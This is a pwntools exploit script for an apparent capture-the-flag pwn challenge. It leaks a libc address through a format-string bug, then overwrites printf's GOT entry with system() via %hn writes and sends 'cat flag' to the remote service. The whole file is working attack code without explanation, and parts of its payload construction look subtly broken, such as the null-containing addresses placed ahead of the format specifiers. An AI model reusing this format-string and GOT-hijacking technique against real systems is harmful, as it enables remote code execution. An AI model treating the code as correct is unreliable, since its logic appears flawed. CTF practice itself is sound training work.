from pwn import *

context(arch='amd64', os='linux', log_level='info')
p = remote("0698dff7.tcp-ctf2.dasctf.com", 9999, ssl=True)
elf = ELF('./pwn')
libc = ELF('./libc.so.6')

# 泄露 libc 地址
p.sendlineafter(b'>>> ', b'%3$p')
libc_leak = int(p.recvline().strip(), 16)
log.success(f"libc leak: {hex(libc_leak)}")

# 计算 libc 基址
libc_start_main_offset = libc.symbols['__libc_start_main']
libc_base = libc_leak - libc_start_main_offset - 240
libc_base = libc_base & ~0xfff
log.success(f"libc base: {hex(libc_base)}")

# 计算目标地址
system_addr = libc_base + libc.symbols['system']
log.success(f"system: {hex(system_addr)}")

printf_got = 0x404028
offset = 6

# 写入 system 地址到 printf GOT
words = [
    (system_addr >> 0) & 0xffff,
    (system_addr >> 16) & 0xffff,
    (system_addr >> 32) & 0xffff,
    (system_addr >> 48) & 0xffff
]

addrs = p64(printf_got) + p64(printf_got + 2) + p64(printf_got + 4) + p64(printf_got + 6)
payload = addrs
written = len(addrs)

for i, word in enumerate(words):
    if word == 0:
        continue
    if word >= written:
        need = word - written
        payload += f'%{need}c%{offset + i}$hn'.encode()
    else:
        need = 0x10000 + word - written
        payload += f'%{need}c%{offset + i}$hn'.encode()
    written = word

log.info(f"Payload length: {len(payload)}")
p.sendlineafter(b'>>> ', payload)
log.success("GOT hijacking sent")
sleep(0.5)

# 直接执行 cat flag（不需要 /bin/sh）
log.info("Executing cat flag...")
p.sendlineafter(b'>>> ', b'cat flag\x00')

# 接收输出
try:
    # 等待输出
    time.sleep(1)
    # 读取所有可用数据
    while True:
        data = p.recv(timeout=1)
        if data:
            print(data.decode())
        else:
            break
except:
    pass

p.interactive()